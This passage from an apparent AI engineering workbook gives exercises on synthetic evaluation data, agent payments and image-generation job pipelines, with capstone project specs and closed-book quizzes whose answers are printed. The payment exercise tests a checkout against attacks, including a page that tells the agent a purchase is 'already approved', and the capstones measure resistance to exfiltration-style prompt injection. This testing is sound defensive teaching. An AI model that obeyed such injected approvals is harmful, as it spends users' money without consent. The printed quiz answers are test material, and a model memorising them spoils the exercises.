  - **Verify:** the worst outcome is a draft the user can see, and the run log records the attempt.

**Checkpoint (closed book):**
1. Why build the run id from the scheduled time, not the start time?
2. What did batching three times a day do in Fitz et al., compared with no notifications?
3. Under the Rule of Two, what should an unattended run that reads mail and private data not be able to do?
<details><summary>Answers</summary>

1. A retried or duplicated run has the same scheduled time, so it dedupes; the start time differs every time (§3).
2. Three daily batches improved attention, productivity and mood; no notifications raised anxiety and fear of missing out (§5).
3. Change things or communicate externally, such as sending mail, without a person (§7).
</details>

---

## 43 — Synthetic data for evaluation and training  ([chapter](43-synthetic-data-for-evaluation-and-training.md))
**Time:** ~5 h · **Needs:** the golden set, your retriever from 04, a local model from Setup for generation, a different model family for judging

- [ ] **43.1 Easy questions** *(Level: Core)*
  - **Goal:** §4.
  - **Do:** generate 200 questions from chunks, and 200 from one-paragraph summaries of the same documents. Run your retriever on both and on the 60 golden-set questions.
  - **Predict:** recall@5 on each set.
  - **Verify:** the chunk-generated set scores highest; report the gap to the golden set.
- [ ] **43.2 Does it rank like people do?** *(Level: Core)*
  - **Goal:** §5.
  - **Do:** pick three retriever configurations. Score them on the synthetic set and on the golden set.
  - **Predict:** whether the order matches.
  - **Verify:** both orders, and the share of synthetic items you judge answerable and correct on a 50-item sample.
- [ ] **43.3 Decontamination** *(Level: Stretch)*
  - **Goal:** §6.
  - **Do:** plant 20 golden-set questions, 10 verbatim and 10 paraphrased, into a 2,000-item synthetic training set. Run a 10-gram filter, then an embedding-similarity filter.
  - **Predict:** how many each filter catches.
  - **Verify:** the counts, and the threshold you chose for the embedding filter.

**Checkpoint (closed book):**
1. What is a synthetic eval set good for, and what should you never report from it?
2. Why do generated questions tend to be easier than real ones?
3. What kept model collapse bounded in Gerstgrasser et al.?
<details><summary>Answers</summary>

1. Comparing system versions; never an absolute quality score on its own (§4).
2. They reuse the source's words and concepts, are single-hop and well-formed; Ma et al. found answer-side concepts in 97 of 100 topics (§4).
3. Accumulating synthetic data alongside the original real data instead of replacing it (§7).
</details>

---

## 44 — Agent payments  ([chapter](44-agent-payments.md))
**Time:** ~3 h · **Needs:** a payment provider's test mode *(optional)*, or a mock checkout you write; no real money

- [ ] **44.1 Evidence and credential** *(Level: Core)*
  - **Goal:** §2, §5.
  - **Do:** model a purchase as two records: a signed approval (merchant, items, total, currency, expiry, how the user authenticated) and a credential scoped to that merchant, amount and expiry.
  - **Predict:** which of five attacks (higher total, other merchant, replay next day, reused credential, a page saying "already approved") each record stops.
  - **Verify:** a test for each attack against your checkout code.
- [ ] **44.2 The approval screen** *(Level: Core)*
  - **Goal:** §9.
  - **Do:** render the approval from structured checkout data. Make the model's summary of the cart wrong on purpose.
  - **Predict:** what the user sees.
  - **Verify:** the screen shows the checkout's real total and merchant, never the model's text.
- [ ] **44.3 An x402-style endpoint** *(Level: Stretch)*
  - **Goal:** §7.
  - **Do:** build a mock endpoint that answers 402 with a price, accepts a signed authorisation with a nonce and validity window, and records settlement after the request runs.
  - **Predict:** what happens on a replayed signature, an expired one, and a request that fails after verification.
  - **Verify:** replays and expired signatures are rejected, and a failed request is not settled.

**Checkpoint (closed book):**
1. What are the two objects every agent-payment design separates?
2. Why can't a revoked mandate be relied on to stop a credential already issued?
3. What does x402 lack that consumer purchases need?
<details><summary>Answers</summary>

1. Evidence of what the user authorised, and a credential scoped to spend only within it (§2).
2. Revocation stops new credentials, not ones already returned, per Stripe's docs. Keep lifetimes short (§5).
3. Chargebacks and disputes: settled payments are irreversible (§7).
</details>

---

## 45 — Image and video generation pipelines  ([chapter](45-image-and-video-generation-pipelines.md))
**Time:** ~4 h · **Needs:** Postgres, object storage (MinIO in Docker works), a stub "provider" you write that takes 5–60 s and sometimes fails; a real image model *(optional)*

- [ ] **45.1 The job model** *(Level: Core)*
  - **Goal:** §2.
  - **Do:** build `POST /generations` that returns a job id, with an idempotency key, state mapping from the stub provider, webhooks that sometimes arrive twice or out of order, and a reconciler.
  - **Predict:** what a double click, a duplicate webhook and a lost webhook each do.
  - **Verify:** one job and one charge per idempotency key; every job reaches a final state.
- [ ] **45.2 Fairness** *(Level: Core)*
  - **Goal:** §4.
  - **Do:** tenant A submits 200 jobs, tenant B submits 5 a minute later. Run with one FIFO queue, then with per-tenant limits and fair sharing.
  - **Predict:** B's median wait in both setups.
  - **Verify:** the measured waits.
- [ ] **45.3 Where provenance dies** *(Level: Stretch)*
  - **Goal:** §8.
  - **Do:** attach a C2PA manifest to a generated image (with the open-source C2PA tools), then resize it, convert it to another format and screenshot it.
  - **Predict:** after which step the manifest is gone.
  - **Verify:** check each file with a C2PA verifier. Then see which files your own record still matches: an exact hash matches only the unchanged file, while a perceptual fingerprint usually survives a resize.

**Checkpoint (closed book):**
1. Why copy outputs to your own storage immediately?
2. What are the three provenance layers, and what defeats each?
3. Why is preempting a diffusion job mid-run expensive?
<details><summary>Answers</summary>

1. Provider links expire, from 10 minutes (Black Forest Labs) to 48 hours (Runway) (§6).
2. C2PA metadata (stripped by re-encoding and uploads), an invisible watermark (removable by determined attacks), your own server-side record (only works for content you can match) (§8).
3. Completed denoising steps are lost unless you saved the intermediate state (§4).
</details>

---

## Capstone projects

Each takes 1–3 days on a laptop and reuses your harness. Record every number with its dataset, n and
hit rule.

**C1 — Retrieval service with a regression gate (P0 + P1).** *(01–04, 08, F, G)*
- **Spec:** FastAPI `POST /search` doing BM25 (tuned analyzer) and bge-small in pgvector HNSW in
  parallel, RRF, then a cross-encoder over the fused top-50. Every response logs `branch_depth`,
  `fusion_depth`, `final_k`, `ef_search` and model names (`04` §6.3). An eval job writes per-query
  rows to DuckDB for SciFact and FiQA. A pytest gate fails when the paired-bootstrap lower bound of
  Δ nDCG@10 against the stored baseline is below −0.01.
- **Acceptance:** the gate fails on a deliberate regression (revert to `text.split()` BM25) and passes
  on a no-op change (a different batch size). Hybrid + rerank beats the best single branch with an
  interval that excludes 0. `ef_search ≥ k` is asserted.
- **Measure:** nDCG@10, recall@100, per-stage p50/p95 at concurrency 4, index size, and the F.1 leak report.

**C2 — Grounded, defended answer API.** *(06, 07, 08, 17)*
- **Spec:** C1 plus generation with 07's schema, a token budget from 06, 17.2's defenses and 17.3's
  code-level tool policy, and an abstain path. A judge validated to κ ≥ 0.7 on at least 100 of your
  own labels scores faithfulness.
- **Acceptance:** citation validity (existing `chunk_id`, verbatim quote) ≥ 95%; abstention recall ≥
  80% on 30 unanswerable questions with over-refusal ≤ 10%; ASR 0 on the exfiltration types by
  construction; benign false-positive rate reported.
- **Measure:** faithfulness, citation validity, abstention precision and recall, ASR per type,
  tokens and latency per answer.

**C3 — Durable research agent behind a gateway.** *(21–25, 23)*
- **Spec:** a LangGraph agent with tools `search`, `read_chunk` and a mock `send_report`, a
  `PostgresSaver`, an `interrupt()` approval before `send_report` with an idempotency key, long-term
  memory with supersession and row-level security, and every LLM call routed through your 23.2
  gateway with the chaos stub as primary.
- **Acceptance:** `kill -9` at any node and a resume produce no duplicate `send_report`; at p = 0.5
  injected 429s, task success drops by less than 5 pp from p = 0; one user never retrieves another
  user's memory, even through the buggy path from 25.3.
- **Measure:** on 30 tasks: success rate, steps and tokens p50/p95, cost per resolved task at a
  stated price, fallback share, and checkpoint bytes per task.
